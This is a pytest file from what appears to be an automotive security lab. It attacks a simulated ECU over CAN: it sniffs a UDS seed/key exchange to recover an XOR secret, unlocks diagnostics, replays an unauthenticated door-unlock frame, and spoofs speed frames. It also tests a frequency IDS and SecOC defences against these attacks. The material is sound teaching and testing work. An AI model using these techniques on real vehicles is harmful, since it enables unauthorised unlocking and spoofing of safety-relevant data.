"""Attacks against the ECU. Each attack is proven as a test: if a future
defence breaks the attack, the test goes red and we SEE it.

These are offensive tests: they show the ECU is currently vulnerable.
Week 3 adds the defences that will (intentionally) turn some of these red.
"""

import socket
import struct

import pytest

from conftest import Diag, IFACE, SECURITY_SECRET

CAN_FMT = "=IB3x8s"
CAN_SIZE = struct.calcsize(CAN_FMT)
RESP_ID = 0x7E8
REQ_ID = 0x7E0


def _raw_sniffer():
    s = socket.socket(socket.AF_CAN, socket.SOCK_RAW, socket.CAN_RAW)
    s.bind((IFACE,))
    s.settimeout(1.0)
    return s


def _recover_secret(sniffer):
    """Drain buffered frames; return the secret once seed and key are seen."""
    seed = key = None
    while seed is None or key is None:
        try:
            raw = sniffer.recv(CAN_SIZE)
        except socket.timeout:
            return None
        can_id, length, data = struct.unpack(CAN_FMT, raw)
        can_id &= socket.CAN_SFF_MASK
        data = data[:length]
        if can_id == RESP_ID and len(data) >= 5 and data[1:3] == bytes([0x67, 0x01]):
            seed = (data[3] << 8) | data[4]
        elif can_id == REQ_ID and len(data) >= 5 and data[1:3] == bytes([0x27, 0x02]):
            key = (data[3] << 8) | data[4]
    return seed ^ key


def test_sniffing_recovers_the_secret(diag):
    """Eavesdropping ONE unlock reveals the fixed secret (0x1234)."""
    sniffer = _raw_sniffer()
    try:
        assert diag.unlock() is True          # a legitimate unlock happens
        secret = _recover_secret(sniffer)     # the attacker watched it
    finally:
        sniffer.close()
    assert secret == SECURITY_SECRET


def test_attacker_unlocks_with_recovered_secret(ecu):
    """With the secret, an attacker unlocks using any fresh seed."""
    attacker = Diag()
    try:
        attacker.request([0x10, 0x03])
        seed_resp = attacker.request([0x27, 0x01])
        seed = (seed_resp[2] << 8) | seed_resp[3]
        key = seed ^ SECURITY_SECRET          # no brute force: computed once
        resp = attacker.request([0x27, 0x02, key >> 8, key & 0xFF])
        assert resp == bytes([0x67, 0x02])    # unlocked on the FIRST try
    finally:
        attacker.close()


def test_naive_key_replay_fails(diag):
    """Replaying a captured key against a NEW seed fails: the seed changed.

    This is why challenge-response beats a dumb replay, and why the real
    weakness is the guessable algorithm, not a replayable key.
    """
    diag.request([0x10, 0x03])
    seed1 = diag.request([0x27, 0x01])
    key1 = ((seed1[2] << 8) | seed1[3]) ^ SECURITY_SECRET  # valid for seed1
    # A new seed is issued; the old key no longer matches.
    diag.request([0x27, 0x01])
    resp = diag.request([0x27, 0x02, key1 >> 8, key1 & 0xFF])
    assert resp == bytes([0x7F, 0x27, 0x35])  # invalidKey


# --- Attack 2: spoofing the speed, and detecting it with a frequency IDS ---

import importlib.util
import subprocess
import time as _time

from conftest import REPO_ROOT


def _load(module_name, relpath):
    spec = importlib.util.spec_from_file_location(module_name, REPO_ROOT / relpath)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_ids_logic_flags_flood_and_unknown():
    """Deterministic: the IDS flags a doubled rate and an unknown ID,
    and does not false-alarm on normal jitter."""
    ids_mod = _load("ids", "defender/ids.py")
    ids = ids_mod.FrequencyIDS(tolerance=1.5)
    ids.learn({0x100: 10.0, 0x123: 10.0, 0x124: 10.0, 0x130: 2.0})

    flagged = {a[0] for a in ids.check(
        {0x100: 10.0, 0x123: 20.0, 0x124: 10.0, 0x130: 2.0, 0x456: 33.0})}
    assert 0x123 in flagged          # spoofer doubled its rate
    assert 0x456 in flagged          # a brand-new ID appeared

    assert ids.check({0x100: 10.0, 0x123: 10.5, 0x124: 9.8, 0x130: 2.0}) == []


def test_spoofing_detected_by_ids_live(ecu):
    """End to end on the bus: learn, start the spoofer, detect 0x123."""
    ids_mod = _load("ids", "defender/ids.py")
    ids = ids_mod.FrequencyIDS(tolerance=1.5)

    ids.learn(ids_mod.count_rates(IFACE, 2.0))      # ECU only
    assert 0x123 in ids.baseline

    spoofer = subprocess.Popen(
        ["python3", str(REPO_ROOT / "attacker" / "spoof_speed.py"),
         IFACE, "250", "4", "40"],                  # 250 km/h, 4 s, every 40 ms
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        _time.sleep(0.5)                            # let the flood ramp up
        alarms = ids.check(ids_mod.count_rates(IFACE, 1.5))
    finally:
        spoofer.terminate()
        spoofer.wait()

    assert any(a[0] == 0x123 for a in alarms), f"IDS missed the spoof: {alarms}"


# --- Attack 3: replay and spoof the door command (SecOC defeats both) ---

import os as _os
import sys
import time as _t

import can as _can

sys.path.insert(0, _os.path.join(_os.path.dirname(__file__), "..", "tools"))
import secoc as _secoc  # noqa: E402

PLAIN_DOOR_ID = 0x3E0
SECURE_DOOR_ID = 0x3F0


def _send(can_id, payload):
    s = socket.socket(socket.AF_CAN, socket.SOCK_RAW, socket.CAN_RAW)
    s.bind((IFACE,))
    data = bytes(payload) + b"\x00" * (8 - len(payload))
    s.send(struct.pack(CAN_FMT, can_id, len(payload), data))
    s.close()


def _locked(timeout=1.2):
    bus = _can.Bus(channel=IFACE, interface="socketcan")
    try:
        deadline = _t.time() + timeout
        state = None
        while _t.time() < deadline:
            msg = bus.recv(timeout=deadline - _t.time())
            if msg is not None and msg.arbitration_id == 0x130:
                state = (msg.data[0] >> 4) & 0x01
        return state
    finally:
        bus.shutdown()


def test_replay_plain_door_works(ecu):
    """The UNAUTHENTICATED command (0x3E0) can be replayed freely."""
    captured = [0x02]                      # an attacker sniffs this unlock
    _send(PLAIN_DOOR_ID, captured)
    _t.sleep(0.2)
    assert _locked() == 0                  # replaying it unlocks: no protection


def test_replay_secure_door_fails(ecu):
    """A captured SecOC unlock replayed later is rejected (stale counter)."""
    unlock = _secoc.secure_frame_data(SECURE_DOOR_ID, 0x02, 50)  # counter 50
    _send(SECURE_DOOR_ID, unlock)          # legitimate unlock
    _t.sleep(0.2)
    assert _locked() == 0

    _send(SECURE_DOOR_ID, _secoc.secure_frame_data(SECURE_DOOR_ID, 0x01, 51))  # lock
    _t.sleep(0.2)
    assert _locked() == 1

    _send(SECURE_DOOR_ID, unlock)          # REPLAY the old counter-50 unlock
    _t.sleep(0.2)
    assert _locked() == 1                  # rejected: car stays locked


def test_spoof_secure_door_fails(ecu):
    """A SecOC unlock with a forged MAC is rejected (no key)."""
    forged = bytes([0x02, 99, 0xAA, 0xBB, 0xCC])  # fresh counter, wrong MAC
    _send(SECURE_DOOR_ID, forged)
    _t.sleep(0.2)
    assert _locked() == 1                  # rejected: car stays locked
